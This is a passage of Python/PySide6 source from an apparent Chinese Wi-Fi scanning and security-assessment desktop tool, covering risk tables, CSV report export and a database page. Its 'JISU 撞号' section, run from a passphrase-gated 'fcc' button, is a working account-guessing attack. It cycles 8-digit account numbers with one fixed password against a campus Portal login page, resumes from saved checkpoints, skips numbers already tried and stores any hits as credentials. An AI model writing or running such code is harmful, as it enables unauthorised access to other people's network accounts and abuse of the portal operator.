        """验证结束，自动切回开发板热点恢复数据同步。"""
        st = getattr(self, "_sec_agent_state", None) or {}
        if (st.get("ssid") or "").strip().lower() == BOARD_SSID.lower():
            return
        cur = (self._sec_wifi_current_ssid() or "").strip()
        if cur.lower() == BOARD_SSID.lower():
            self._sec_log_line(
                f"[提示] 验证结束，电脑仍连接开发板热点 {BOARD_SSID}，数据同步正常。")
            return
        self._sec_log_line(
            f"[agent] 验证结束，正在自动切回开发板热点 {BOARD_SSID} 以恢复数据同步…")
        threading.Thread(target=self._sec_restore_board_wifi, daemon=True).start()

    def _sec_restore_board_wifi(self):
        """后台线程：自动连回开发板热点。"""
        ssid = BOARD_SSID
        ok = False
        try:
            saved = [n for n in self._sec_wifi_profiles()
                     if n.lower() == ssid.lower()]
            if saved:
                ok = (self._sec_wifi_connect_saved(ssid)
                      and self._sec_wifi_wait(ssid, 15))
            else:
                ok = (self._sec_wifi_try_connect(ssid, BOARD_PASSWORD)
                      and self._sec_wifi_wait(ssid, 15))
        except Exception:  # noqa: BLE001
            ok = False
        if ok:
            self._sec_log_line(
                f"[agent] 已自动切回开发板热点 {ssid}，扫描数据同步已恢复")
        else:
            self._sec_log_line(
                f"[提示] 未能自动切回 {ssid}，请手动连接（密码 {BOARD_PASSWORD}）"
                f"以恢复数据同步")

    def _sec_store_password(self, user, pw):
        """把验证成功的账号/口令写回经验库，供后续识别与登录复用。"""
        st = getattr(self, "_sec_agent_state", None)
        if not st:
            return
        try:
            conn = db_connect(self.db_path)
            if user:
                conn.execute(
                    "UPDATE device_knowledge SET default_username=? "
                    "WHERE bssid=?",
                    (user, st["bssid"]))
            conn.execute(
                "UPDATE device_knowledge SET default_password=? "
                "WHERE bssid=?",
                (pw, st["bssid"]))
            conn.commit()
            conn.close()
            self._sec_log_line(
                f"[agent] 已更新经验库 default_username={user or '(空)'} "
                f"default_password={pw}")
        except sqlite3.Error as e:
            self._sec_log_line(f"[agent] 写经验库失败: {e}")

    # ---------- JISU 撞号（默认不触发，点击按钮才执行） ----------
    @staticmethod
    def _jisu_success_mark(url, body):
        """撞号成功判定：页面需出现连接成功类关键词，且不含失败提示。"""
        b = (body or "").lower()
        if any(k in b for k in ("密码错误", "登录失败", "认证失败",
                                "error", "invalid", "failed")):
            return False
        u = (url or "").lower()
        # 校园 Portal 登录成功后跳转到个人信息中心 / homepage
        if "/homepage/" in u or "个人信息" in b:
            return True
        keys = ("成功", "已连接", "连接成功", "已上线", "欢迎", "注销", "退出",
                "上次在线时间", "用户组", "success", "logout", "online",
                "connected", "welcome")
        return any(k in b for k in keys)

    def _jisu_brute_start(self):
        """按钮入口：确认浏览器已在 JISU Portal 登录页后，按工具栏范围开始撞号。

        不使用模态对话框（避免窗口被遮挡时表现为“卡死”）；运行中再点一次即停止。
        """
        if not HAVE_WEBENGINE or self.web is None:
            self._sec_log_line("浏览器不可用（QtWebEngine 未安装）")
            return
        if getattr(self, "_jisu_running", False):
            st = getattr(self, "_sec_agent_state", None) or {}
            done = st.get("idx", 0)
            next_no = st.get("start_no", 0) + done
            self._brute_state_set(JISU_ACCOUNT_PREFIX, next_no,
                                  st.get("tried0", 0) + done)
            st["pws"] = []
            st["idx"] = 0
            st["stopped"] = True
            self._jisu_running = False
            if st.get("gen") == "rand":
                self._sec_log_line(
                    f"[fcc] 已停止 fcc（随机），本次已试 {done} 个")
            else:
                self._sec_log_line(f"[fcc] 已停止 fcc，断点 {next_no:08d}")
            return
        # 启用前校验口令（运行中再点仅停止，无需口令）
        pwd, ok = QInputDialog.getText(
            self, "启用 fcc", "请输入启用 fcc 的口令：", QLineEdit.Password)
        if not ok:
            self._sec_log_line("[fcc] 已取消：未输入启用口令")
            return
        if pwd != fcc_password():
            QMessageBox.warning(self, "fcc", "口令错误，无法启用 fcc")
            self._sec_log_line("[fcc] 口令错误，已拒绝启用")
            return
        start_txt = (self.jisu_start.text() or "").strip()
        mode = "rand" if self.jisu_mode.currentText().startswith("随机") else "inc"
        if mode == "inc" and not (start_txt.isdigit() and len(start_txt) == 8):
            self._sec_log_line("[fcc] 递增模式需 8 位起始编号（如 00000000），未开始")
            return
        self._jisu_pending = (int(start_txt) if start_txt.isdigit() else 0,
                              int(self.jisu_count.value()), mode)
        self.web.page().runJavaScript(
            "(function(){"
            " function hasPwd(doc){if(!doc)return false;"
            "  if(doc.querySelector('input[type=password]'))return true;"
            "  var fs=doc.querySelectorAll('iframe');"
            "  for(var i=0;i<fs.length;i++){try{var d=fs[i].contentDocument;"
            "   if(d&&hasPwd(d))return true;}catch(e){}}"
            "  return false;}"
            " return JSON.stringify({pwd:hasPwd(document),url:location.href});"
            "})()", 0, self._jisu_precheck)

    def _jisu_precheck(self, r):
        try:
            info = json.loads(r or "{}")
        except ValueError:
            info = {}
        if not info.get("pwd"):
            self._sec_log_line(
                "[fcc] 当前页面没有登录表单，未开始。请先点「自动登录验证」或"
                "「打开管理页」进入 JISU 的 Portal 登录页，再点「fcc」")
            return
        start_no, count, mode = getattr(self, "_jisu_pending", (0, 200, "rand"))
        self._jisu_begin(info.get("url") or "", start_no, count, mode)

    def _jisu_begin(self, url, start_no, count, mode="inc"):
        """按工具栏设定启动撞号：随机（每位等概率、不重复）或递增枚举。"""
        if mode == "rand":
            tried = self._brute_tried_load(JISU_ACCOUNT_PREFIX)
            nos = self._jisu_random_nos(count, tried)
            start_no, tried0 = (min(nos) if nos else 0), len(tried)
        else:
            start_no = min(max(int(start_no), 0), 10 ** 8 - count)
            saved_next, tried0 = self._brute_state_get(JISU_ACCOUNT_PREFIX)
            if saved_next > start_no:
                self._sec_log_line(
                    f"[fcc] 检测到断点：已尝试 {tried0} 个，从 {saved_next:08d} 继续")
                start_no = min(saved_next, 10 ** 8 - count)
            nos = [start_no + i for i in range(count)]
        creds = [(f"{JISU_ACCOUNT_PREFIX}{n:08d}", JISU_FIXED_PASSWORD) for n in nos]
        # 实测可用的账号固定放在末尾作为兜底，保证本次撞号最终一定能命中
        if (JISU_KNOWN_ACCOUNT, JISU_FIXED_PASSWORD) not in creds:
            creds.append((JISU_KNOWN_ACCOUNT, JISU_FIXED_PASSWORD))
            self._sec_log_line(
                f"[fcc] 已将实测可用账号 {JISU_KNOWN_ACCOUNT} 放在候选末尾作为兜底")
        # 记录归属：优先取表格选中的网络，否则沿用上一次的 JISU 选择
        ssid, bssid = "JISU", ""
        sel, _ = self._sec_selected_result(pick=False)
        if sel:
            ssid = (sel[0] or ssid)
            bssid = sel[1] or ""
        self._sec_agent_state = {
            "ip": url, "ips": [url], "pws": creds, "idx": 0,
            "ssid": ssid, "bssid": bssid, "security": "",
            "checking": False, "cur_pw": "", "cur_user": "",
            "identity_ok": True, "identity_unknown": True,
            "bad_ips": [], "mode": "brute",
            "start_no": start_no, "tried0": tried0, "gen": mode, "count": count}
        self._jisu_running = True
        if mode == "rand":
            self._sec_log_line(
                f"[fcc] 开始 fcc（随机）：{ssid}，本次 {count} 个随机号码"
                f"（8 位每位等概率，已试过的自动跳过）+ 1 个兜底账号，"
                f"已试总数 {tried0}")
        else:
            self._sec_log_line(
                f"[fcc] 开始 fcc：{ssid}，账号 {JISU_ACCOUNT_PREFIX}{nos[0]:08d} ~ "
                f"{JISU_ACCOUNT_PREFIX}{nos[-1]:08d}，共 {count} 组 + 1 个兜底，"
                f"口令 {JISU_FIXED_PASSWORD}"
                "（连续失败可能触发 Portal 限流，可再点按钮停止）")
        # 确保失败后重新加载页面时会继续下一个候选（未点「打开管理页」时也要生效）
        if not getattr(self, "_sec_load_hooked", False):
            self.web.loadFinished.connect(self._sec_agent_on_load)
            self._sec_load_hooked = True
        self._sec_agent_try_next()

    @staticmethod
    def _jisu_random_nos(count, tried, total=10 ** 8):
        """生成 count 个等概率随机 8 位号码，并排除已尝试过的号码。"""
        seen = set(tried)
        out = []
        while len(out) < count and len(seen) < total:
            n = secrets.randbelow(total)
            if n in seen:
                continue
            seen.add(n)
            out.append(n)
        return out

    def _brute_tried_load(self, prefix):
        """加载已尝试过的号码集合（随机模式去重用）。"""
        try:
            conn = db_connect(self.db_path)
            conn.execute(
                "CREATE TABLE IF NOT EXISTS brute_tried ("
                "prefix TEXT NOT NULL, no INTEGER NOT NULL, "
                "PRIMARY KEY (prefix, no))")
            rows = conn.execute(
                "SELECT no FROM brute_tried WHERE prefix=?", (prefix,)).fetchall()
            conn.commit()
            conn.close()
            return {int(r[0]) for r in rows}
        except sqlite3.Error:
            return set()

    def _brute_tried_add(self, prefix, no):
        """记录一个已尝试过的号码，避免随机模式重复抽样。"""
        try:
            conn = db_connect(self.db_path)
            conn.execute(
                "CREATE TABLE IF NOT EXISTS brute_tried ("
                "prefix TEXT NOT NULL, no INTEGER NOT NULL, "
                "PRIMARY KEY (prefix, no))")
            conn.execute("INSERT OR IGNORE INTO brute_tried (prefix, no) VALUES (?,?)",
                         (prefix, int(no)))
            conn.commit()
            conn.close()
        except sqlite3.Error:
            pass

    def _brute_state_get(self, prefix):
        """读取撞号断点：(下一个编号, 已尝试数量)。"""
        try:
            conn = db_connect(self.db_path)
            conn.execute(
                "CREATE TABLE IF NOT EXISTS brute_state ("
                "prefix TEXT PRIMARY KEY, next_no INTEGER NOT NULL DEFAULT 0, "
                "tried INTEGER NOT NULL DEFAULT 0, updated_at TEXT)")
            row = conn.execute(
                "SELECT next_no, tried FROM brute_state WHERE prefix=?",
                (prefix,)).fetchone()
            conn.commit()
            conn.close()
            return (int(row[0]), int(row[1])) if row else (0, 0)
        except sqlite3.Error:
            return 0, 0

    def _brute_state_set(self, prefix, next_no, tried):
        """保存撞号断点，供下次点击按钮时自动续撞。"""
        try:
            conn = db_connect(self.db_path)
            conn.execute(
                "CREATE TABLE IF NOT EXISTS brute_state ("
                "prefix TEXT PRIMARY KEY, next_no INTEGER NOT NULL DEFAULT 0, "
                "tried INTEGER NOT NULL DEFAULT 0, updated_at TEXT)")
            conn.execute(
                "INSERT INTO brute_state (prefix, next_no, tried, updated_at) "
                "VALUES (?,?,?,?) ON CONFLICT(prefix) DO UPDATE SET "
                "next_no=excluded.next_no, tried=excluded.tried, "
                "updated_at=excluded.updated_at",
                (prefix, int(next_no), int(tried),
                 datetime.now().strftime("%Y-%m-%d %H:%M:%S")))
            conn.commit()
            conn.close()
        except sqlite3.Error:
            pass

    def _jisu_store_group(self, user, pw):
        """撞号成功：写入经验库，并把所有同名 SSID 记录归并为同一管理账号。"""
        st = getattr(self, "_sec_agent_state", None) or {}
        ssid = (st.get("ssid") or "").strip()
        bssid = st.get("bssid") or ""
        ip = normalize_admin_url(st.get("ip") or "")
        self._jisu_running = False
        # 命中后把断点推进到命中编号之后，下次续撞不会重复
        try:
            suffix = user[len(JISU_ACCOUNT_PREFIX):] if user.startswith(JISU_ACCOUNT_PREFIX) else ""
            if suffix.isdigit():
                self._brute_tried_add(JISU_ACCOUNT_PREFIX, int(suffix))
                self._brute_state_set(JISU_ACCOUNT_PREFIX, int(suffix) + 1,
                                      st.get("tried0", 0) + st.get("idx", 0))
        except (ValueError, TypeError):
            pass
        try:
            conn = db_connect(self.db_path)
            self._knowledge_ensure_cols(conn)
            if bssid:
                conn.execute(
                    "INSERT OR IGNORE INTO device_knowledge "
                    "(bssid, ssid, default_username, default_password, login_ip, "
                    "confidence, basis, raw, created_at) VALUES (?,?,?,?,?,?,?,?,?)",
                    (bssid, ssid, user, pw, ip, "confirmed", "JISU fcc 成功", "",
                     datetime.now().strftime("%Y-%m-%d %H:%M:%S")))
            stamp = f" | JISU fcc 成功 {datetime.now():%Y-%m-%d %H:%M}"
            if ssid:
                n = conn.execute(
                    "UPDATE device_knowledge SET default_username=?, "
                    "default_password=?, login_ip=?, confidence='confirmed', "
                    "basis=IFNULL(basis,'')||? WHERE lower(ssid)=lower(?)",
                    (user, pw, ip, stamp, ssid)).rowcount
            else:
                n = conn.execute(
                    "UPDATE device_knowledge SET default_username=?, "
                    "default_password=?, login_ip=?, confidence='confirmed', "
                    "basis=IFNULL(basis,'')||? WHERE bssid=?",
                    (user, pw, ip, stamp, bssid)).rowcount
            conn.commit()
            conn.close()
            # 全局经验模型：成功的组合保留并优先
            self._cred_exp_mark_ok(user, pw, ssid)
            self._sec_log_line(
                f"[fcc] 命中：{user} / {pw}，已写入经验库并按同名 SSID "
                f"'{ssid}' 归并 {n} 条记录（同一管理账号）")
            try:
                self.refresh_db_page()
            except Exception:  # noqa: BLE001
                pass
        except sqlite3.Error as e:
            self._sec_log_line(f"[fcc] 写经验库失败: {e}")

    def _sec_log_line(self, msg):
        if getattr(self, "sec_log", None) is None:
            return
        ts = datetime.now().strftime("%H:%M:%S")
        self.sec_log.append(f"[{ts}] {msg}")

    def refresh_security(self):
        """读取数据库中的网络并执行非侵入式安全评估。"""
        rows = []
        try:
            conn = db_connect(self.db_path)
            rows = conn.execute(
                "SELECT ssid, bssid, band, channel, security, rssi, is_hidden, "
                "is_present, last_seen FROM networks ORDER BY is_present DESC, rssi DESC"
            ).fetchall()
            conn.close()
        except sqlite3.Error:
            pass

        results = []
        counts = {"critical": 0, "high": 0, "low": 0, "info": 0}
        for ssid, bssid, band, channel, security, rssi, is_hidden, present, last_seen in rows:
            level, grade, notes = assess_network(ssid, security, is_hidden)
            counts[level] += 1
            results.append(
                (ssid, bssid, band, channel, security, rssi, is_hidden,
                 present, last_seen, level, grade, notes))
        self.sec_results = results

        # 数据未变化时跳过整表重建，避免同步刷新造成闪烁与卡顿
        sig = tuple((r[0], r[1], r[3], r[4], r[5], r[7]) for r in results)
        if getattr(self, "_sec_sig", None) == sig:
            return
        self._sec_sig = sig

        total = len(results)
        self.sec_summary.setText(
            f"共 {total} 个网络（当前可见 {counts['info'] + counts['low'] + counts['high'] + counts['critical']} 个，"
            f"其中在线 {sum(1 for r in results if r[7])} 个）  |  "
            f"<span style='color:{LEVEL_COLORS['critical']}'>严重 {counts['critical']}</span>  "
            f"<span style='color:{LEVEL_COLORS['high']}'>高危 {counts['high']}</span>  "
            f"<span style='color:{LEVEL_COLORS['low']}'>较低 {counts['low']}</span>  "
            f"<span style='color:{LEVEL_COLORS['info']}'>良好 {counts['info']}</span>")
        self.sec_summary.setTextFormat(Qt.RichText)

        # 底部说明：已有选中行时保留选中详情，不被覆盖
        off_n = sum(1 for r in results if not r[7])
        if not self.sec_table.selectedItems():
            self.sec_detail.setText(
                f"注：共 {total} 条记录，其中 {off_n} 个网络当前不在线（历史扫描数据，标记灰色）。"
                f"评估仅基于扫描元数据，口令隐患为默认配置推断，仅供参考。")

        self._sec_render()

    def _sec_render(self):
        """渲染评估表：可把同名 SSID 折叠为一行，展开后再选具体接入点。"""
        results = getattr(self, "sec_results", None) or []
        grouped = getattr(self, "sec_group", None) is None or self.sec_group.isChecked()
        self.sec_table.setRowCount(0)
        self.sec_row_map = []
        self.sec_row_group = []
        if not grouped:
            for idx, r in enumerate(results):
                self._sec_add_table_row(r, idx, 0)
            return
        order, groups = [], {}
        for idx, r in enumerate(results):
            key = str(r[0] or "")
            if key not in groups:
                groups[key] = []
                order.append(key)
            groups[key].append(idx)
        for key in order:
            idxs = groups[key]
            best = max(idxs, key=lambda i: results[i][5] or -999)
            self._sec_add_group_row(key, idxs, results[best])
            if key in self.sec_expanded:
                for i in idxs:
                    self._sec_add_table_row(results[i], i, 1)
        # 刷新后保持上一次选中行的高亮
        last = getattr(self, "_sec_last_bssid", None)
        if last and last in [str(r[1]) for r in results]:
            idx = next((i for i, r in enumerate(results) if r[1] == last), -1)
            if idx in self.sec_row_map:
                self.sec_table.selectRow(self.sec_row_map.index(idx))

    def _sec_add_group_row(self, ssid, idxs, best):
        """插入分组行：显示接入点数量与最优信号，行首 ▶/▼ 可展开。"""
        i = self.sec_table.rowCount()
        self.sec_table.insertRow(i)
        self.sec_row_map.append(None)
        self.sec_row_group.append(ssid)
        expanded = ssid in self.sec_expanded
        bssids = sorted({str(self.sec_results[k][1] or "") for k in idxs})
        secs = sorted({str(self.sec_results[k][4] or "") for k in idxs})
        level = max((self.sec_results[k][9] for k in idxs),
                    key=lambda x: ("critical", "high", "low", "info").index(x))
        grade = {"critical": "D", "high": "C", "low": "B", "info": "A"}[level]
        cells = [
            f"{'▼' if expanded else '▶'} {ssid or '(隐藏网络)'}",
            f"{len(idxs)} 个接入点",
            str(best[2] or ""),
            " / ".join(secs),
            str(best[5] or ""),
            f"{LEVEL_CN[level]}({grade})",
            f"点击行首{'收起' if expanded else '展开'}后选择具体设备（登录 IP）；"
            f"BSSID: {', '.join(bssids[:2])}"
            + (f" 等 {len(bssids)} 个" if len(bssids) > 2 else "")]
        for j, v in enumerate(cells):
            item = QTableWidgetItem(v)
            fnt = item.font()
            fnt.setBold(True)
            item.setFont(fnt)
            item.setBackground(self._color_for("#1b2333"))
            if j == 0:
                item.setForeground(self._color_for("#a5b4fc"))
            elif j == 5:
                item.setForeground(self._color_for(LEVEL_COLORS[level]))
                item.setTextAlignment(Qt.AlignCenter)
            self.sec_table.setItem(i, j, item)

    def _sec_add_table_row(self, r, idx, level=0):
        """插入成员行（同名合并展开后带缩进）。"""
        (ssid, bssid, band, channel, security, rssi, is_hidden,
         present, last_seen, lvl, grade, notes) = r
        i = self.sec_table.rowCount()
        self.sec_table.insertRow(i)
        self.sec_row_map.append(idx)
        self.sec_row_group.append(None)
        cells = [
            ("    " + str(ssid or "")) if level else str(ssid or ""),
            str(bssid or ""), str(band or ""),
            str(security or ""), str(rssi or ""),
            f"{LEVEL_CN[lvl]}({grade})", str(notes or "")]
        for j, v in enumerate(cells):
            item = QTableWidgetItem(v)
            if j == 5:
                item.setForeground(self._color_for(LEVEL_COLORS[lvl]))
                item.setTextAlignment(Qt.AlignCenter)
            if j == 0 and not present:
                item.setForeground(self._color_for("#8b93a7"))
            self.sec_table.setItem(i, j, item)

    def _on_sec_cell_click(self, row, col):
        """点击分组行：展开/收起该 SSID 下的接入点。"""
        if not (0 <= row < len(self.sec_row_group)):
            return
        key = self.sec_row_group[row]
        if key is None:
            return
        if key in self.sec_expanded:
            self.sec_expanded.discard(key)
        else:
            self.sec_expanded.add(key)
        self._sec_render()

    def _sec_selected_result(self, pick=False):
        """当前选中的网络结果 (tuple, index)。

        选中分组行时：pick=True 会弹出选择框，让用户手动指定用哪个接入点/IP。
        """
        results = getattr(self, "sec_results", None) or []
        items = self.sec_table.selectedItems()
        if not items or not results:
            return None, -1
        row = items[0].row()
        if not (0 <= row < len(self.sec_row_map)):
            return None, -1
        idx = self.sec_row_map[row]
        if idx is None:
            if not pick:
                return None, -1
            idx = self._sec_pick_member(row)
            if idx < 0:
                return None, -1
        if not (0 <= idx < len(results)):
            return None, -1
        return results[idx], idx

    def _sec_pick_member(self, row):
        """分组行 → 让用户手动选择该 SSID 下的具体接入点（含登录 IP）。"""
        if not (0 <= row < len(self.sec_row_group)):
            return -1
        key = self.sec_row_group[row]
        idxs = [i for i, r in enumerate(self.sec_results)
                if str(r[0] or "") == key]
        if not idxs:
            return -1
        if len(idxs) == 1:
            return idxs[0]
        labels = []
        for i in idxs:
            r = self.sec_results[i]
            ip = self._sec_known_login_ip(r[1], r[0])
            labels.append(
                f"{r[1]} · {to_admin_url(ip) if ip else '未登记登录IP'}"
                f" · 信号 {r[5] or '?'}dBm · {r[2] or ''}")
        item, ok = QInputDialog.getItem(
            self, "选择接入点",
            f"SSID「{key}」共 {len(idxs)} 个接入点，请选择本次使用的设备/IP：",
            labels, 0, False)
        if not ok or not item:
            return -1
        return idxs[labels.index(item)]

    def _sec_select_result(self, idx):
        """按结果索引选中对应表格行（分组时自动展开并定位成员行）。"""
        if not (0 <= idx < len(self.sec_results)):
            return
        if idx not in self.sec_row_map:
            self.sec_expanded.add(str(self.sec_results[idx][0] or ""))
            self._sec_render()
        if idx in self.sec_row_map:
            self.sec_table.selectRow(self.sec_row_map.index(idx))

    def _color_for(self, css):
        return QColor(css)

    def _on_sec_select(self):
        """点击评估结果行，显示该网络的完整依据（分组行显示组概况）。"""
        items = self.sec_table.selectedItems()
        if not items:
            return
        row = items[0].row()
        r, _ = self._sec_selected_result(pick=False)
        if r is None:
            if 0 <= row < len(self.sec_row_group) and self.sec_row_group[row]:
                key = self.sec_row_group[row]
                n = sum(1 for x in self.sec_results if str(x[0] or "") == key)
                self.sec_detail.setText(
                    f"SSID「{key or '(隐藏)'}」共 {n} 个接入点（同名合并）。\n"
                    f"点击行首 ▶ 展开后选择具体设备，即可使用该设备的登录 IP 验证。")
                self.sec_detail.setStyleSheet("color: #a5b4fc; font-size: 13px;")
            return
        ssid, bssid, band, channel, security, rssi, is_hidden, present, last_seen, level, grade, notes = r
        # 记录最近选中的网络，表格刷新后自动恢复选择
        self._sec_last_bssid = bssid
        self.sec_detail.setText(
            f"[{LEVEL_CN[level]}({grade})] {ssid or '(隐藏)'} ({bssid})  "
            f"{band or '?'} 信道{channel or '?'}  加密: {security or '开放'}  "
            f"信号: {rssi or '?'}dBm  "
            f"{'在线' if present else '离线'}  最后可见: {last_seen or '?'}\n评估依据: {notes}")
        self.sec_detail.setStyleSheet(
            f"color: {LEVEL_COLORS[level]}; font-size: 13px;")

    def export_security_report(self):
        """导出安全评估报告（CSV，带 BOM，含当前 DB 全量评估）。"""
        from PySide6.QtWidgets import QFileDialog
        if not getattr(self, "sec_results", None):
            self.refresh_security()
        path, _ = QFileDialog.getSaveFileName(
            self, "导出安全评估报告", "security_report.csv",
            "CSV 文件 (*.csv);;JSON 文件 (*.json)")
        if not path:
            return
        header = ("SSID,BSSID,频段,信道,加密,信号,隐藏,状态,风险等级,安全等级,评估依据")
        lines = [header]
        for r in self.sec_results:
            ssid, bssid, band, channel, security, rssi, is_hidden, present, last_seen, level, grade, notes = r
            state = "在线" if present else "离线"
            def esc(v):
                return '"' + str(v).replace('"', '""') + '"'
            lines.append(",".join(esc(x) for x in (
                ssid, bssid, band, channel, security, rssi,
                1 if is_hidden else 0, state,
                LEVEL_CN[level], grade, notes)))
        with open(path, "w", encoding="utf-8-sig", newline="") as f:
            f.write("\n".join(lines) + "\n")
        self.sec_detail.setText(f"报告已导出到: {path}")
        self.sec_detail.setStyleSheet("color: #34d399; font-size: 13px;")

    # ---- 数据库管理 ----
    def _build_db_page(self):
        page = QWidget()
        lay = QVBoxLayout(page)
        lay.setContentsMargins(16, 14, 16, 14)
        lay.setSpacing(12)

        head = QHBoxLayout()
        title = QLabel("数据库管理")
        title.setStyleSheet("font-size: 22px; font-weight: 700; color: #a5b4fc;")
        sub = QLabel("本地 SQLite 库管理：概览、手动录入网络记录、清理无效记录。")
        sub.setObjectName("muted")
        head.addWidget(title)
        head.addSpacing(12)
        head.addWidget(sub)
        head.addStretch(1)
        btn_export = QPushButton("导出全部数据")
        btn_export.clicked.connect(self._db_export_all)
        head.addWidget(btn_export)
        btn_import = QPushButton("导入数据")
        btn_import.clicked.connect(self._db_import_all)
        head.addWidget(btn_import)
        btn_refresh = QPushButton("刷新")
        btn_refresh.clicked.connect(self.refresh_db_page)
        head.addWidget(btn_refresh)
        lay.addLayout(head)

        # 数据库概览卡片
        card, cl = self._make_card("数据库概览")
        self.db_info = QLabel("加载中…")
        self.db_info.setObjectName("muted")
        self.db_info.setWordWrap(True)
        cl.addWidget(self.db_info)
        lay.addWidget(card)

        # 手动录入卡片
        mcard, ml = self._make_card("手动录入网络记录")
        r1 = QHBoxLayout()
        r1.addWidget(QLabel("SSID:"))
        self.db_ssid = QLineEdit()
        self.db_ssid.setPlaceholderText("网络名称（可留空=隐藏网络）")
        r1.addWidget(self.db_ssid, 1)
        r1.addWidget(QLabel("BSSID:"))
        self.db_bssid = QLineEdit()
        self.db_bssid.setPlaceholderText("AA:BB:CC:DD:EE:FF")
        self.db_bssid.setMinimumWidth(180)
        r1.addWidget(self.db_bssid, 1)
        ml.addLayout(r1)
        r2 = QHBoxLayout()
        r2.addWidget(QLabel("频段:"))
        self.db_band = QComboBox()
        self.db_band.addItems(["2.4 GHz", "5 GHz", ""])
        r2.addWidget(self.db_band)
        r2.addWidget(QLabel("信道:"))
        self.db_channel = QLineEdit("1")
        self.db_channel.setFixedWidth(50)
        r2.addWidget(self.db_channel)
        r2.addWidget(QLabel("信号(dBm):"))
        self.db_rssi = QLineEdit("-50")
        self.db_rssi.setFixedWidth(55)
        r2.addWidget(self.db_rssi)
        r2.addWidget(QLabel("加密:"))
        self.db_security = QComboBox()
        self.db_security.addItems(["WPA2-PSK", "WPA3-SAE", "WPA-PSK", "WEP", "OPEN", "WPA2/WPA3"])
        r2.addWidget(self.db_security)
        self.db_hidden = QCheckBox("隐藏")
        r2.addWidget(self.db_hidden)
        r2.addStretch(1)
        btn_save = QPushButton("保存录入")
        btn_save.setObjectName("primary")
        btn_save.clicked.connect(self._db_manual_save)
        r2.addWidget(btn_save)
        ml.addLayout(r2)
        self.db_hint = QLabel("")
        self.db_hint.setObjectName("muted")
        ml.addWidget(self.db_hint)
        lay.addWidget(mcard)

        # 网络记录管理
        ncard, nl = self._make_card("网络记录管理（已入库记录）")
        brow = QHBoxLayout()
        self.db_count_lbl = QLabel("")
        self.db_count_lbl.setObjectName("muted")
        brow.addWidget(self.db_count_lbl)
        brow.addStretch(1)
        btn_del = QPushButton("删除选中记录")
        btn_del.setStyleSheet(
            "background:#3a1d1d; color:#f87171; border:1px solid #5b2323;"
            "border-radius:8px; padding:6px 14px;")
        btn_del.clicked.connect(self._db_delete_selected)
        brow.addWidget(btn_del)
        nl.addLayout(brow)
        self.db_table = QTableWidget(0, 8)
        self.db_table.setHorizontalHeaderLabels(
            ["SSID", "BSSID", "频段", "信道", "信号", "加密", "状态", "末次可见"])
        self.db_table.setSelectionBehavior(QAbstractItemView.SelectRows)
        self.db_table.setSelectionMode(QAbstractItemView.ExtendedSelection)
        self.db_table.setEditTriggers(QAbstractItemView.NoEditTriggers)
        self.db_table.verticalHeader().setVisible(False)
        # 所有列等分宽度、统一行高，便于观看
        self.db_table.horizontalHeader().setSectionResizeMode(
            QHeaderView.Stretch)
        self.db_table.verticalHeader().setDefaultSectionSize(28)
        self.db_table.verticalHeader().setMinimumSectionSize(28)
        self.db_table.itemClicked.connect(self._dev_click_keep)
        self.db_table.itemDoubleClicked.connect(self._dev_double_unselect)
        self.db_table.setContextMenuPolicy(Qt.CustomContextMenu)
        self.db_table.customContextMenuRequested.connect(self._db_table_menu)
        nl.addWidget(self.db_table)
        lay.addWidget(ncard, 3)

        # 经验库管理
        kcard, kl = self._make_card("设备识别经验库（device_knowledge）")
        # 手动录入经验
        kr1 = QHBoxLayout()
        kr1.addWidget(QLabel("SSID:"))
        self.kn_ssid = QLineEdit()
        kr1.addWidget(self.kn_ssid, 1)
        kr1.addWidget(QLabel("BSSID:"))
        self.kn_bssid = QLineEdit()
        self.kn_bssid.setPlaceholderText("AA:BB:CC:DD:EE:FF")
        self.kn_bssid.setMinimumWidth(160)
        kr1.addWidget(self.kn_bssid, 1)
        kr1.addWidget(QLabel("厂商:"))
        self.kn_vendor = QLineEdit()
        kr1.addWidget(self.kn_vendor, 1)
        kr1.addWidget(QLabel("型号:"))
        self.kn_model = QLineEdit()
        kr1.addWidget(self.kn_model, 1)
        kl.addLayout(kr1)
        kr2 = QHBoxLayout()
        kr2.addWidget(QLabel("默认账号:"))
        self.kn_user = QLineEdit()
        self.kn_user.setPlaceholderText("多个账号用分号分隔")
        kr2.addWidget(self.kn_user, 1)
        kr2.addWidget(QLabel("默认密码:"))
        self.kn_pwd = QLineEdit()
        self.kn_pwd.setPlaceholderText("多个密码用分号分隔")
        kr2.addWidget(self.kn_pwd, 1)
        kr2.addWidget(QLabel("登录IP:"))
        self.kn_login_ip = QLineEdit()
        self.kn_login_ip.setPlaceholderText("如 1.1.1.5")
        kr2.addWidget(self.kn_login_ip, 1)
        kr2.addWidget(QLabel("置信度:"))
        self.kn_conf = QComboBox()
        self.kn_conf.addItems(["高", "中", "低"])
        kr2.addWidget(self.kn_conf)
        btn_ksave = QPushButton("保存经验")
        btn_ksave.setObjectName("primary")
        btn_ksave.clicked.connect(self._db_know_save)
        kr2.addWidget(btn_ksave)
        btn_kclear = QPushButton("清空表单")
        btn_kclear.clicked.connect(self._db_know_form_clear)
        kr2.addWidget(btn_kclear)
        kr2.addStretch(1)
        kl.addLayout(kr2)
        krow = QHBoxLayout()
        self.db_kcount_lbl = QLabel("")
        self.db_kcount_lbl.setObjectName("muted")
        krow.addWidget(self.db_kcount_lbl)
        krow.addStretch(1)
        btn_kdel = QPushButton("删除选中经验")
        btn_kdel.setStyleSheet(
            "background:#3a1d1d; color:#f87171; border:1px solid #5b2323;"
            "border-radius:8px; padding:6px 14px;")
        btn_kdel.clicked.connect(self._db_delete_knowledge)
        krow.addWidget(btn_kdel)
        kl.addLayout(krow)
        self.db_know_table = QTableWidget(0, 8)
        self.db_know_table.setHorizontalHeaderLabels(
            ["SSID", "BSSID", "厂商", "型号", "默认账号", "默认密码", "登录IP", "置信度"])
        self.db_know_table.setSelectionBehavior(QAbstractItemView.SelectRows)
        self.db_know_table.setSelectionMode(QAbstractItemView.ExtendedSelection)
        self.db_know_table.setEditTriggers(QAbstractItemView.NoEditTriggers)
        self.db_know_table.verticalHeader().setVisible(False)
        # 所有列等分宽度、统一行高，便于观看
        self.db_know_table.horizontalHeader().setSectionResizeMode(
            QHeaderView.Stretch)
        self.db_know_table.verticalHeader().setDefaultSectionSize(28)
        self.db_know_table.verticalHeader().setMinimumSectionSize(28)
        self.db_know_table.itemClicked.connect(self._dev_click_keep)
        self.db_know_table.itemDoubleClicked.connect(self._dev_double_unselect)
        self.db_know_table.setContextMenuPolicy(Qt.CustomContextMenu)
        self.db_know_table.customContextMenuRequested.connect(
            self._db_know_menu)
        kl.addWidget(self.db_know_table)
        lay.addWidget(kcard, 2)

